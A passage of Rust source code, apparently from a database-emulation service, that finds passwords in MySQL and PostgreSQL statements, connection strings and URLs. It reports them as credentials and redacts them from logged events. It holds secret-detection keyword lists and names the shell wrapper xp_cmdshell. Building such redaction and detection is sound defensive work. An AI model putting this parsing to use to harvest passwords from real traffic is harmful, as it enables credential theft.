//! Account passwords written in SQL text: found so that they can be reported as credentials,
//! and cut out of the text before it goes into an event.
//!
//! One rule covers the statement forms: a literal introduced by `IDENTIFIED …` or by a word
//! ending in `password` (with the signs and words that may stand between) is a secret,
//! wherever that appears; so is the value written into a password column by `INSERT`. A string
//! literal that itself holds such a statement, a connection string or a URL with a password is
//! searched the same way, so wrappers (`PREPARE … FROM`, `EXECUTE IMMEDIATE`, dollar-quoted
//! bodies, `dblink`, `xp_cmdshell`) need no list of their own. Nothing here changes what the
//! engine answers. The same file is used by the MySQL and PostgreSQL engines.
//!
//! **Only bytes that a credential event of the same session reports are cut, and nothing
//! else is.** Every function that cuts takes the reported passwords ([`Reports`]) as its
//! input, and cuts the password's own bytes where they were read ([`Secret::at`]): the rest of
//! the literal, the statement and every text taken from them stay readable.
//!
//! The engines cut their own events with this. A caller that takes other text from a statement
//! (a target, a file name, an object name) cuts it the same way: [`find`] the statement's
//! secrets, report them, then [`Found::cut_value`] each text.

use std::collections::{BTreeMap, HashSet, VecDeque};
use std::ops::Range;

use crate::sqltok::{Dialect, Token, TokenKind, decode_hex, tokenize, unescape_byte};

/// Strings inside strings that are searched.
const MAX_DEPTH: u8 = 3;
/// Tokens allowed between a word and the literal it introduces.
const MAX_STEPS: usize = 16;
/// Longest account name kept.
const MAX_NAME: usize = 256;
/// Most reported passwords remembered ([`Reported`]).
const MAX_REPORTED: usize = 1024;
/// Most places of one text looked at for a password that no statement introduces (URLs, the
/// values of each key of a connection string), whether they hold one or not.
const MAX_IN_ONE_STRING: usize = 64;
/// Most alternatives (`… OR plugin USING …`) read after one `IDENTIFIED`.
const MAX_ALTERNATIVES: usize = 16;
/// Most password columns of one `INSERT`.
const MAX_PASSWORD_COLUMNS: usize = 16;
/// What replaces a secret in a text.
pub const REDACTED: &str = "<redacted>";

/// One password (or stored hash) written in a statement.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Secret {
    /// Bytes of the text that hold it (the whole literal).
    pub span: Range<usize>,
    /// Bytes of the text that are the password itself, as written, in order: a password
    /// split over adjacent literals has one range in each.
    pub at: Vec<Range<usize>>,
    /// The password or hash; empty for a placeholder.
    pub value: Vec<u8>,
    /// Set when the value is a stored password hash rather than a password.
    pub scheme: Option<String>,
    /// The account the statement is about, when it names one.
    pub account: Option<String>,
    /// The secret is the bound parameter with this position (from 0).
    pub param: Option<usize>,
    /// A variable (`@name`) stands where the password would: written as such (the value is
    /// then empty), or as a value of a connection string (the value is then the name).
    pub variable: Option<String>,
}

impl Secret {
    /// Whether there is a password to report: not a placeholder, not a bare variable.
    pub fn is_written(&self) -> bool {
        self.param.is_none() && !(self.variable.is_some() && self.value.is_empty())
    }
}

/// The secrets of one text.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Found {
    /// In order of position.
    pub secrets: Vec<Secret>,
}

/// Which passwords credential events report: the only bytes [`Found::redact`] cuts.
pub trait Reports {
    /// Whether `password` is one of them.
    fn reports(&self, password: &[u8]) -> bool;

    /// Whether `start` begins one of them: for a copy that a length limit cut inside it.
    fn begins(&self, start: &[u8]) -> bool;
}

/// The passwords one session reported (the [`MAX_REPORTED`] reported most recently).
#[derive(Clone, Debug, Default)]
pub struct Reported(VecDeque<Vec<u8>>);

impl Reported {
    /// Remembers that a credential event reports `password`.
    pub fn note(&mut self, password: &[u8]) {
        if password.is_empty() {
            return;
        }
        // Reported again: it moves to the back.
        let known = self.0.iter().position(|p| p == password);
        let kept = match known.and_then(|i| self.0.remove(i)) {
            Some(kept) => kept,
            None => {
                if self.0.len() >= MAX_REPORTED {
                    self.0.pop_front();
                }
                password.to_vec()
            }
        };
        self.0.push_back(kept);
    }
}

impl Reports for Reported {
    fn reports(&self, password: &[u8]) -> bool {
        self.0.iter().any(|p| p == password)
    }

    fn begins(&self, start: &[u8]) -> bool {
        !start.is_empty() && self.0.iter().any(|p| p.starts_with(start))
    }
}

/// `text` with each of `ranges` replaced by [`REDACTED`] (overlapping ranges once).
fn blank(text: &[u8], mut ranges: Vec<Range<usize>>) -> Vec<u8> {
    ranges.sort_by_key(|r| (r.start, r.end));
    let mut out = Vec::with_capacity(text.len());
    let mut done = 0;
    for r in ranges {
        if r.start < done || r.end > text.len() || r.is_empty() {
            continue;
        }
        out.extend_from_slice(text.get(done..r.start).unwrap_or_default());
        out.extend_from_slice(REDACTED.as_bytes());
        done = r.end;
    }
    out.extend_from_slice(text.get(done..).unwrap_or_default());
    out
}

impl Found {
    /// No secret.
    pub fn is_empty(&self) -> bool {
        self.secrets.is_empty()
    }

    /// The positions of the bound parameters that stand for a password.
    pub fn bound_params(&self) -> HashSet<usize> {
        self.secrets.iter().filter_map(|s| s.param).collect()
    }

    /// The places of `text` (the text the secrets were found in) that hold a password
    /// `reported` has.
    fn places(&self, text: &[u8], reported: &(impl Reports + ?Sized)) -> Vec<Range<usize>> {
        self.secrets
            .iter()
            .filter(|s| s.is_written() && !s.value.is_empty())
            .filter(|s| {
                reported.reports(&s.value)
                    // Cut off by the end of the text: the start of a reported one.
                    || (s.at.last().is_some_and(|r| r.end == text.len())
                        && reported.begins(&s.value))
            })
            .flat_map(|s| s.at.iter().cloned())
            .collect()
    }

    /// `text`, the text these secrets were found in, with the bytes of every reported
    /// password replaced.
    pub fn redact(&self, text: &[u8], reported: &(impl Reports + ?Sized)) -> Vec<u8> {
        blank(text, self.places(text, reported))
    }

    /// `value` — a text taken from the statement, such as a connection target, a file name or
    /// an object name — with any reported password cut where it stands in it; `None` when
    /// nothing is cut.
    pub fn cut_value(
        &self,
        value: &str,
        dialect: &Dialect,
        max_tokens: usize,
        reported: &(impl Reports + ?Sized),
    ) -> Option<String> {
        if value.is_empty() {
            return None;
        }
        let bytes = value.as_bytes();
        let is_password = self
            .secrets
            .iter()
            .any(|s| s.is_written() && s.value == bytes)
            && reported.reports(bytes);
        if is_password {
            return Some(REDACTED.to_owned());
        }
        // The value may itself be a statement, a connection string or a command line.
        let mut places = find(bytes, dialect, max_tokens).places(bytes, reported);
        places.extend(connection_passwords(bytes).places(bytes, reported));
        (!places.is_empty()).then(|| String::from_utf8_lossy(&blank(bytes, places)).into_owned())
    }
}

/// The passwords of `text` read as a connection string, a URL or a command line that holds
/// one (not as SQL): for a value such as a bound parameter.
pub fn connection_passwords(text: &[u8]) -> Found {
    let secrets = conninfo(text)
        .into_iter()
        .map(|c| Secret {
            span: c.at.clone(),
            value: text.get(c.at.clone()).unwrap_or_default().to_vec(),
            at: vec![c.at],
            scheme: None,
            account: c.user,
            param: None,
            variable: c.variable,
        })
        .collect();
    Found { secrets }
}

/// Cheap test for the words without which a text holds no secret.
fn mentions(text: &[u8]) -> bool {
    const HINTS: [&[u8]; 6] = [
        b"password",
        b"passwd",
        b"identified",
        b"authentication_string",
        b"pwd",
        b"://",
    ];
    HINTS
        .iter()
        .any(|h| text.windows(h.len()).any(|w| w.eq_ignore_ascii_case(h)))
}

/// Finds the secrets of `text`, read as SQL of `dialect`; at most `max_tokens` of it are
/// tokenised.
pub fn find(text: &[u8], dialect: &Dialect, max_tokens: usize) -> Found {
    find_at(text, dialect, max_tokens, 0)
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Intro {
    Identified,
    Password,
}

fn intro(t: &Token) -> Option<Intro> {
    if !matches!(
        t.kind,
        TokenKind::Word | TokenKind::QuotedIdent | TokenKind::Variable
    ) {
        return None;
    }
    if t.is_word("identified") {
        return Some(Intro::Identified);
    }
    let v = t.value.trim_start_matches('@').to_ascii_lowercase();
    (v.ends_with("password") || v.ends_with("passwd") || v == "authentication_string")
        .then_some(Intro::Password)
}

fn is_value(t: &Token) -> bool {
    matches!(
        t.kind,
        TokenKind::String | TokenKind::Hex | TokenKind::Param
    )
}

/// A variable such as `@p` (not a system variable `@@x`).
fn is_variable(t: &Token) -> bool {
    t.kind == TokenKind::Variable && t.value.starts_with('@') && !t.value.starts_with("@@")
}

/// No space between the tokens at `k` and `k + 1`.
fn joined(t: &[Token], k: usize) -> bool {
    matches!((t.get(k), t.get(k + 1)), (Some(a), Some(b)) if a.span.end == b.span.start)
}

/// The string at `at` is a Unicode string: `U&'…'`.
fn unicode_string(t: &[Token], at: usize) -> bool {
    at.checked_sub(2).is_some_and(|u| {
        t.get(u).is_some_and(|p| p.is_word("u"))
            && t.get(u + 1)
                .is_some_and(|p| p.kind == TokenKind::Operator && p.value == "&")
            && joined(t, u)
            && joined(t, u + 1)
    })
}

/// The index of the literal that starts at `j`, past what may stand before it: a character set
/// introducer (`_utf8'x'`) or the `U&` of a Unicode string.
fn literal_at(t: &[Token], j: usize) -> Option<usize> {
    let tok = t.get(j)?;
    if is_value(tok) {
        return Some(j);
    }
    let string = |k: usize| t.get(k).is_some_and(|p| p.kind == TokenKind::String);
    if tok.kind == TokenKind::Word && tok.value.starts_with('_') && joined(t, j) && string(j + 1) {
        return Some(j + 1);
    }
    (string(j + 2) && unicode_string(t, j + 2) && joined(t, j)).then_some(j + 2)
}

/// Literals after `IDENTIFIED`: `BY …`, `WITH plugin BY|AS …`, `BY PASSWORD …`,
/// `VIA plugin USING … OR plugin USING …`. The flag is the plugin of an `AS 'hash'`.
fn identified(t: &[Token], from: usize, out: &mut Vec<(usize, Option<String>)>) {
    let mut j = from.saturating_add(1);
    let mut plugin: Option<String> = None;
    let mut stored: Option<String> = None;
    let name = |k: usize| t.get(k).map(|p| p.value.to_ascii_lowercase());
    let mut steps = 0;
    let mut alternatives = 0;
    while steps < MAX_STEPS {
        steps += 1;
        count_step();
        let Some(tok) = t.get(j) else { return };
        if tok.is_word("by") || tok.is_word("using") || tok.is_word("password") || tok.is_punct("(")
        {
            j += 1;
        } else if tok.is_word("as") {
            stored = Some(plugin.clone().unwrap_or_else(|| "mysql".into()));
            j += 1;
        } else if tok.is_word("with") || tok.is_word("via") || tok.is_word("or") {
            plugin = name(j + 1);
            j += 2;
        } else if let Some(at) = literal_at(t, j) {
            j = at;
            out.push((j, stored.take()));
            let mut k = j + 1;
            while t.get(k).is_some_and(|p| p.is_punct(")")) && k < j + 4 {
                k += 1;
            }
            alternatives += 1;
            if alternatives >= MAX_ALTERNATIVES || !t.get(k).is_some_and(|p| p.is_word("or")) {
                return;
            }
            j = k;
            // Another alternative: allow it its own steps.
            steps = 0;
        } else {
            return;
        }
    }
}

/// The literal after a `…password` word, and the account of a `FOR account =` in between.
fn password(t: &[Token], from: usize) -> Option<(usize, Option<usize>)> {
    let mut j = from.saturating_add(1);
    let mut account = None;
    if t.get(j).is_some_and(|p| p.is_word("for")) {
        account = Some(j + 1);
        let end = t.len().min(j + 12);
        j = (j + 1..end).find(|&k| t.get(k).is_some_and(|p| p.is_punct("=") || p.is_word("to")))?
            + 1;
    }
    for _ in 0..MAX_STEPS {
        let tok = t.get(j)?;
        if ["=", ":=", "(", ":"].iter().any(|p| tok.is_punct(p)) {
            j += 1;
        } else if is_variable(tok) {
            return Some((j, account));
        } else {
            return literal_at(t, j).map(|at| (at, account));
        }
    }
    None
}

/// The name a token gives an account, if it is one.
fn account_name(t: &[Token], at: usize) -> Option<String> {
    let mut at = at;
    while t
        .get(at)
        .is_some_and(|p| p.is_word("if") || p.is_word("not") || p.is_word("exists"))
    {
        at += 1;
    }
    let tok = t.get(at)?;
    let named = match tok.kind {
        TokenKind::Word => !matches!(
            tok.value.as_str(),
            "current_user" | "session_user" | "user" | "current_role" | "set" | "where"
        ),
        TokenKind::QuotedIdent | TokenKind::String => true,
        _ => false,
    };
    named.then(|| truncate(&tok.value, MAX_NAME))
}

fn truncate(s: &str, max: usize) -> String {
    let mut end = max.min(s.len());
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    s.get(..end).unwrap_or_default().to_owned()
}

/// The stored-hash forms servers print.
fn hash_form(v: &[u8]) -> Option<&'static str> {
    let hex = |b: &[u8]| b.iter().all(u8::is_ascii_hexdigit);
    match v {
        [b'*', rest @ ..] if rest.len() == 40 && hex(rest) => Some("mysql_native_password"),
        [b'm', b'd', b'5', rest @ ..] if rest.len() == 32 && hex(rest) => Some("md5"),
        _ if v.starts_with(b"SCRAM-SHA-256$") => Some("scram-sha-256"),
        _ if v.starts_with(b"$A$") => Some("caching_sha2_password"),
        _ => None,
    }
}

/// What a literal stands for, and where each of its bytes stands in the text.
struct Decoded {
    bytes: Vec<u8>,
    /// One position per byte of `bytes`, then the position after the last one.
    at: Vec<usize>,
}

impl Decoded {
    /// `bytes` written as they are from `start`.
    fn verbatim(bytes: &[u8], start: usize) -> Self {
        Self {
            bytes: bytes.to_vec(),
            at: (start..=start.saturating_add(bytes.len())).collect(),
        }
    }

    /// Bytes whose places are not known one by one: all of `span`.
    fn whole(bytes: Vec<u8>, span: &Range<usize>) -> Self {
        let mut at = vec![span.start; bytes.len()];
        at.push(span.end);
        Self { bytes, at }
    }

    /// The bytes of the text that the decoded bytes `range` stand for.
    fn source(&self, range: &Range<usize>) -> Range<usize> {
        let end = self.at.last().copied().unwrap_or_default();
        let at = |i: usize| self.at.get(i).copied().unwrap_or(end);
        at(range.start)..at(range.end)
    }

    fn places(&self) -> Range<usize> {
        self.source(&(0..self.bytes.len()))
    }
}

/// The bytes a literal stands for, without the loss of a conversion to text.
fn literal_bytes(text: &[u8], tok: &Token, dialect: &Dialect) -> Decoded {
    let s = text.get(tok.span.clone()).unwrap_or_default();
    let base = tok.span.start;
    if tok.kind == TokenKind::Hex {
        let digits = if s.starts_with(b"0x") || s.starts_with(b"0X") {
            2
        } else {
            s.iter().position(|&b| b == b'\'').map_or(0, |p| p + 1)
        };
        return match decode_hex(&tok.value) {
            Some(bytes) => {
                let start = base.saturating_add(digits);
                let at = (0..=bytes.len()).map(|i| start + 2 * i).collect();
                Decoded { bytes, at }
            }
            None => Decoded::whole(tok.value.clone().into_bytes(), &tok.span),
        };
    }
    if dialect.dollar_quoting && s.first() == Some(&b'$') {
        let tag = s
            .iter()
            .skip(1)
            .position(|&b| b == b'$')
            .map_or(s.len(), |p| p + 2);
        let body = s.get(tag..).unwrap_or_default();
        let close = s.get(..tag).unwrap_or_default();
        return Decoded::verbatim(
            body.strip_suffix(close).unwrap_or(body),
            base.saturating_add(tag),
        );
    }
    let Some(open) = s.iter().position(|&b| b == b'\'' || b == b'"') else {
        return Decoded::whole(tok.value.clone().into_bytes(), &tok.span);
    };
    let quote = s.get(open).copied().unwrap_or(b'\'');
    let e_string = s.get(..open).is_some_and(|p| p.eq_ignore_ascii_case(b"e"));
    let escapes = dialect.backslash_escapes || e_string;
    let mut out = Vec::new();
    let mut at = Vec::new();
    let mut i = open + 1;
    while let Some(&c) = s.get(i) {
        let from = base.saturating_add(i);
        if e_string && c == b'\\' {
            let (used, byte) = c_escape(s.get(i + 1..).unwrap_or_default(), &mut out);
            out.extend(byte);
            i += 1 + used;
        } else if escapes && c == b'\\' {
            if let Some(&n) = s.get(i + 1) {
                out.push(unescape_byte(n));
            }
            i += 2;
        } else if c == quote {
            if s.get(i + 1) != Some(&quote) {
                break;
            }
            out.push(quote);
            i += 2;
        } else {
            out.push(c);
            i += 1;
        }
        at.resize(out.len(), from);
    }
    at.push(base.saturating_add(i.min(s.len())));
    Decoded { bytes: out, at }
}

/// The number that the first digits of `s` (at most `max`) write in `radix`, and how many
/// they are.
fn digits(s: &[u8], radix: u32, max: usize) -> (u32, usize) {
    let mut value = 0u32;
    let mut used = 0;
    for &b in s.iter().take(max) {
        let Some(d) = char::from(b).to_digit(radix) else {
            break;
        };
        value = value.saturating_mul(radix).saturating_add(d);
        used += 1;
    }
    (value, used)
}

fn push_char(out: &mut Vec<u8>, code: u32) {
    let c = char::from_u32(code).unwrap_or(char::REPLACEMENT_CHARACTER);
    out.extend_from_slice(c.encode_utf8(&mut [0; 4]).as_bytes());
}

/// One escape of an `E'…'` string, the backslash consumed: the bytes used, and the byte it
/// stands for when it is not a code point (which is appended to `out`).
fn c_escape(s: &[u8], out: &mut Vec<u8>) -> (usize, Option<u8>) {
    let low_byte = |v: u32| u8::try_from(v & 0xff).ok();
    match s.first() {
        None => (0, None),
        Some(b'x') => match digits(s.get(1..).unwrap_or_default(), 16, 2) {
            (_, 0) => (1, Some(b'x')),
            (v, n) => (1 + n, low_byte(v)),
        },
        Some(&u @ (b'u' | b'U')) => {
            let width = if u == b'u' { 4 } else { 8 };
            let (v, n) = digits(s.get(1..).unwrap_or_default(), 16, width);
            if n == width {
                push_char(out, v);
                (1 + n, None)
            } else {
                (1, Some(u))
            }
        }
        Some(b'0'..=b'7') => {
            let (v, n) = digits(s, 8, 3);
            (n, low_byte(v))
        }
        Some(b'f') => (1, Some(0x0c)),
        Some(&n) => (1, Some(unescape_byte(n))),
    }
}

/// The text of a `U&'…'` string whose escapes start with `escape`: `\XXXX`, `\+XXXXXX` and
/// the escape character doubled.
fn unicode_escapes(literal: &Decoded, escape: u8) -> Decoded {
    let s = literal.bytes.as_slice();
    let mut out = Vec::new();
    let mut at = Vec::new();
    let mut i = 0;
    while let Some(&c) = s.get(i) {
        at.resize(out.len(), literal.source(&(i..i)).start);
        let from = literal.source(&(i..i)).start;
        let rest = s.get(i + 1..).unwrap_or_default();
        let (skip, width) = match rest.first() {
            _ if c != escape => (0, 0),
            Some(&n) if n == escape => {
                out.push(escape);
                at.resize(out.len(), from);
                i += 2;
                continue;
            }
            Some(b'+') => (1, 6),
            _ => (0, 4),
        };
        let (v, n) = digits(rest.get(skip..).unwrap_or_default(), 16, width);
        if width > 0 && n == width {
            push_char(&mut out, v);
            i += 1 + skip + n;
        } else {
            out.push(c);
            i += 1;
        }
        at.resize(out.len(), from);
    }
    at.push(literal.places().end);
    Decoded { bytes: out, at }
}

/// The value of the string at `at`, with the escapes of a Unicode string and its `UESCAPE`.
fn value_of(text: &[u8], t: &[Token], at: usize, dialect: &Dialect) -> Decoded {
    let Some(tok) = t.get(at) else {
        return Decoded::verbatim(&[], 0);
    };
    let bytes = literal_bytes(text, tok, dialect);
    if !unicode_string(t, at) {
        return bytes;
    }
    let escape = t
        .get(at + 1)
        .filter(|p| p.is_word("uescape"))
        .and_then(|_| t.get(at + 2))
        .and_then(|p| p.value.bytes().next())
        .unwrap_or(b'\\');
    unicode_escapes(&bytes, escape)
}

/// Whether PostgreSQL joins two strings with only `gap` between them: blanks and `--`
/// comments, with a new line among them.
fn joins_lines(mut gap: &[u8]) -> bool {
    let mut line = false;
    loop {
        gap = match gap {
            [] => return line,
            [b'\n' | b'\r', rest @ ..] => {
                line = true;
                rest
            }
            [b' ' | b'\t' | 0x0b | 0x0c, rest @ ..] => rest,
            [b'-', b'-', rest @ ..] => {
                let end = rest.iter().position(|c| matches!(c, b'\n' | b'\r'));
                rest.get(end.unwrap_or(rest.len())..).unwrap_or_default()
            }
            _ => return false,
        };
    }
}

/// Most tokens looked back for the `CONCAT` a string is an argument of.
const MAX_ENCLOSING: usize = 32;

/// Whether the string written from `first` to `last` is only a part of the value written
/// there: joined to something by `||` or `+`, or an argument of `CONCAT`. The rest is not
/// known here, so no password is read from it.
fn partial(t: &[Token], first: usize, last: usize) -> bool {
    let joins = |p: &Token| p.kind == TokenKind::Operator && (p.value == "||" || p.value == "+");
    // After it, past the parentheses and casts around it.
    let mut k = last.saturating_add(1);
    for _ in 0..4 {
        match t.get(k) {
            Some(p) if p.is_punct(")") => k = k.saturating_add(1),
            Some(p) if p.value == "::" => k = k.saturating_add(2),
            Some(p) if joins(p) => return true,
            _ => break,
        }
    }
    // Before it, past the parentheses opened around it.
    let mut k = first;
    while first - k < 4
        && k.checked_sub(1)
            .and_then(|p| t.get(p))
            .is_some_and(|p| p.is_punct("("))
    {
        k -= 1;
    }
    if k.checked_sub(1).and_then(|p| t.get(p)).is_some_and(joins) {
        return true;
    }
    // A `CONCAT(` still open.
    let mut closed = 0usize;
    for k in (first.saturating_sub(MAX_ENCLOSING)..first).rev() {
        let Some(p) = t.get(k) else { break };
        if p.is_punct(")") {
            closed += 1;
        } else if p.is_punct("(") && closed > 0 {
            closed -= 1;
        } else if p.is_punct("(")
            && k.checked_sub(1)
                .and_then(|f| t.get(f))
                .is_some_and(|f| f.is_word("concat") || f.is_word("concat_ws"))
        {
            return true;
        } else if p.is_punct(";") {
            break;
        }
    }
    false
}

/// The strings written right after the one at `at`, which the server joins to it: any space
/// or comment between them in MySQL, [`joins_lines`] in PostgreSQL. Returns their indexes.
fn continued(text: &[u8], t: &[Token], at: usize, dialect: &Dialect) -> Vec<usize> {
    let mut out = Vec::new();
    let needs_line = dialect.dollar_quoting;
    if !needs_line && !dialect.backslash_escapes {
        return out;
    }
    let mut k = at;
    while let (Some(a), Some(b)) = (t.get(k), t.get(k + 1)) {
        let between = text.get(a.span.end..b.span.start).unwrap_or_default();
        if a.kind != TokenKind::String
            || b.kind != TokenKind::String
            || between.is_empty()
            || (needs_line && !joins_lines(between))
        {
            break;
        }
        k += 1;
        out.push(k);
    }
    out
}

/// Whether the string is a list of `key=value` pairs separated by semicolons (ODBC, OLE DB,
/// ADO) rather than by spaces (libpq).
fn semicolon_separated(lower: &str) -> bool {
    let libpq = ["host=", "hostaddr=", "dbname=", "sslmode=", "port="]
        .iter()
        .any(|k| {
            lower.match_indices(k).any(|(i, _)| {
                lower
                    .get(..i)
                    .and_then(|p| p.chars().next_back())
                    .is_none_or(|c| c.is_ascii_whitespace())
            })
        });
    !libpq && lower.contains(';')
}

/// A password in a connection string or a URL: where it stands, and who it is for.
struct Connection {
    at: Range<usize>,
    user: Option<String>,
    variable: Option<String>,
}

/// Ranges of bytes that do not overlap.
#[derive(Default)]
struct Taken(BTreeMap<usize, usize>);

impl Taken {
    fn overlaps(&self, r: &Range<usize>) -> bool {
        self.0
            .range(..r.end)
            .next_back()
            .is_some_and(|(_, &end)| end > r.start)
    }

    fn add(&mut self, r: &Range<usize>) {
        self.0.insert(r.start, r.end);
    }
}

#[cfg(test)]
thread_local! {
    /// Bytes and words looked at by the scans that start over from many places.
    static STEPS: std::cell::Cell<u64> = const { std::cell::Cell::new(0) };
}

/// Counts a step of a scan (tests only).
#[inline]
fn count_step() {
    #[cfg(test)]
    STEPS.with(|n| n.set(n.get() + 1));
}

/// Where the next byte of a kind stands, remembered: asked from places that only move
/// forward, each byte of the text is looked at once.
struct NextByte<F> {
    ends: F,
    from: usize,
    found: usize,
}

impl<F: Fn(u8) -> bool> NextByte<F> {
    fn new(ends: F) -> Self {
        Self {
            ends,
            from: usize::MAX,
            found: 0,
        }
    }

    /// The first such byte of `s` at or after `from`, or the length of `s`.
    fn at(&mut self, s: &[u8], from: usize) -> usize {
        if from < self.from || from > self.found {
            let ends = &self.ends;
            self.found = s
                .get(from..)
                .and_then(|r| {
                    r.iter().position(|&b| {
                        count_step();
                        ends(b)
                    })
                })
                .map_or(s.len(), |p| from + p);
            self.from = from;
        }
        self.found
    }
}

/// What ends the authority of a URL, and what ends the URL.
fn url_stop(b: u8) -> bool {
    b.is_ascii_whitespace() || matches!(b, b'?' | b'#' | b'\'' | b'"')
}

/// The scans [`url_password`] shares between the URLs of one text.
struct UrlScan {
    authority_end: NextByte<fn(u8) -> bool>,
    url_end: NextByte<fn(u8) -> bool>,
    at_sign: NextByte<fn(u8) -> bool>,
}

impl UrlScan {
    fn new() -> Self {
        Self {
            authority_end: NextByte::new(|b| b == b'/' || url_stop(b)),
            url_end: NextByte::new(url_stop),
            at_sign: NextByte::new(|b| b == b'@'),
        }
    }
}

/// The password of the URL whose authority starts at `from`.
fn url_password(
    s: &[u8],
    from: usize,
    scan: &mut UrlScan,
) -> Option<(Range<usize>, Option<String>)> {
    let authority = s.get(from..scan.authority_end.at(s, from))?;
    let info = match authority.iter().rposition(|&b| b == b'@') {
        Some(at) => authority.get(..at)?,
        None => {
            // A `/` in the password ended the authority early: what follows a `:` is not a
            // port, and an `@` comes later.
            let colon = authority.iter().position(|&b| b == b':')?;
            if authority.get(colon + 1..)?.iter().all(u8::is_ascii_digit) {
                return None;
            }
            let at = scan.at_sign.at(s, from);
            if at >= scan.url_end.at(s, from) {
                return None;
            }
            s.get(from..at)?
        }
    };
    let colon = info.iter().position(|&b| b == b':')?;
    let user = info.get(..colon).filter(|u| !u.is_empty());
    (colon + 1 < info.len()).then(|| {
        (
            from + colon + 1..from + info.len(),
            user.map(|u| truncate(&String::from_utf8_lossy(u), MAX_NAME)),
        )
    })
}

/// The values of the `key=value` pairs of `s` for `key`: what ends an unquoted value depends
/// on the kind of string.
fn pair_values(s: &[u8], lower: &[u8], key: &[u8], semicolons: bool) -> Vec<Range<usize>> {
    let mut quote = NextByte::new(|b| b == b'\'');
    let mut brace = NextByte::new(|b| b == b'}');
    let mut query = NextByte::new(|b: u8| b.is_ascii_whitespace() || matches!(b, b'&' | b'#'));
    let mut semicolon = NextByte::new(|b| b == b';');
    let mut space = NextByte::new(|b: u8| b.is_ascii_whitespace());
    let mut out = Vec::new();
    let mut looked_at = 0;
    for (i, _) in lower
        .windows(key.len())
        .enumerate()
        .filter(|(_, w)| *w == key)
    {
        if looked_at >= MAX_IN_ONE_STRING {
            break;
        }
        let before = i.checked_sub(1).and_then(|k| s.get(k)).copied();
        if before.is_some_and(|c| !c.is_ascii_whitespace() && !matches!(c, b';' | b'&' | b'?')) {
            continue;
        }
        let skip_spaces = |mut k: usize| {
            while s.get(k).is_some_and(u8::is_ascii_whitespace) {
                count_step();
                k += 1;
            }
            k
        };
        let k = skip_spaces(i + key.len());
        if s.get(k) != Some(&b'=') {
            continue;
        }
        looked_at += 1;
        let mut from = skip_spaces(k + 1);
        let end = match s.get(from) {
            Some(b'\'') => {
                from += 1;
                quote.at(s, from)
            }
            Some(b'{') => {
                from += 1;
                brace.at(s, from)
            }
            // A URL query: `;` and spaces belong to the value only when encoded.
            _ if matches!(before, Some(b'?' | b'&')) => query.at(s, from),
            _ if semicolons => semicolon.at(s, from),
            _ => space.at(s, from),
        };
        if from < end && s.get(from) != Some(&b'%') {
            out.push(from..end);
        }
    }
    out
}

/// Whether `v` stands for a value given elsewhere (`$1`, `?`).
fn placeholder(v: &[u8]) -> bool {
    matches!(v, [b'?'])
        || matches!(v, [b'$', digits @ ..] if !digits.is_empty()
            && digits.iter().all(u8::is_ascii_digit))
}

/// Passwords in a connection string (`host=… password=…`) or a URL with user information,
/// every one of them.
fn conninfo(s: &[u8]) -> Vec<Connection> {
    let mut out: Vec<Connection> = Vec::new();
    let mut taken = Taken::default();
    let mut scan = UrlScan::new();
    for (i, _) in s
        .windows(3)
        .enumerate()
        .filter(|(_, w)| *w == b"://")
        .take(MAX_IN_ONE_STRING)
    {
        if let Some((at, user)) = url_password(s, i + 3, &mut scan)
            && !taken.overlaps(&at)
        {
            taken.add(&at);
            out.push(Connection {
                at,
                user,
                variable: None,
            });
        }
    }
    let lower = s.to_ascii_lowercase();
    let semicolons = semicolon_separated(&String::from_utf8_lossy(&lower));
    let user = [&b"user"[..], b"uid"]
        .iter()
        .find_map(|k| pair_values(s, &lower, k, semicolons).into_iter().next())
        .and_then(|r| s.get(r))
        .map(|u| truncate(&String::from_utf8_lossy(u), MAX_NAME));
    for key in [&b"password"[..], b"pwd"] {
        for at in pair_values(s, &lower, key, semicolons) {
            let v = s.get(at.clone()).unwrap_or_default();
            if taken.overlaps(&at) || placeholder(v) {
                continue;
            }
            taken.add(&at);
            let variable = matches!(v, [b'@', name @ ..] if !name.is_empty()
                && name.iter().all(|&c| c.is_ascii_alphanumeric() || c == b'_'))
            .then(|| String::from_utf8_lossy(v).into_owned());
            out.push(Connection {
                at,
                user: user.clone(),
                variable,
            });
        }
    }
    out.sort_by_key(|c| c.at.start);
    out
}

/// The columns of `INSERT INTO t (…) VALUES (…), …` whose values are passwords.
fn password_column(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    ["password", "passwd", "pwd", "password_hash", "passwd_hash"]
        .iter()
        .any(|w| name.ends_with(w))
        || name == "authentication_string"
}

/// The pieces of a parenthesised list that opens at `open`, and the index after it. `None`
/// when `open` is not `(`.
fn list(t: &[Token], open: usize) -> Option<(Vec<Range<usize>>, usize)> {
    if !t.get(open)?.is_punct("(") {
        return None;
    }
    let mut pieces = Vec::new();
    let mut depth = 0usize;
    let mut from = open + 1;
    for (i, tok) in t.iter().enumerate().skip(open) {
        if tok.is_punct("(") {
            depth += 1;
        } else if tok.is_punct(")") {
            depth = depth.saturating_sub(1);
            if depth == 0 {
                pieces.push(from..i);
                return Some((pieces, i + 1));
            }
        } else if depth == 1 && tok.is_punct(",") {
            pieces.push(from..i);
            from = i + 1;
        }
    }
    pieces.push(from..t.len());
    Some((pieces, t.len()))
}

/// Marks the values an `INSERT` (or `REPLACE`) writes into password columns.
fn inserted(t: &[Token], base: usize, marked: &mut Marked) {
    if !t
        .first()
        .is_some_and(|p| p.is_word("insert") || p.is_word("replace"))
    {
        return;
    }
    let Some(open) = t.iter().take(16).position(|p| p.is_punct("(")) else {
        return;
    };
    let Some((columns, mut i)) = list(t, open) else {
        return;
    };
    let name = |r: &Range<usize>| {
        t.get(r.clone())
            .and_then(<[Token]>::last)
            .map(|p| p.value.clone())
            .unwrap_or_default()
    };
    let passwords: Vec<usize> = columns
        .iter()
        .enumerate()
        .filter(|(_, c)| password_column(&name(c)))
        .map(|(k, _)| k)
        .take(MAX_PASSWORD_COLUMNS)
        .collect();
    let account = columns.iter().position(|c| {
        [
            "user",
            "username",
            "user_name",
            "login",
            "name",
            "account",
            "email",
            "uid",
        ]
        .iter()
        .any(|w| name(c).eq_ignore_ascii_case(w))
    });
    if passwords.is_empty()
        || !t
            .get(i)
            .is_some_and(|p| p.is_word("values") || p.is_word("value"))
    {
        return;
    }
    i += 1;
    let literal = |r: &Range<usize>| r.clone().find(|&k| t.get(k).is_some_and(is_value));
    while let Some((values, after)) = list(t, i) {
        let who = account
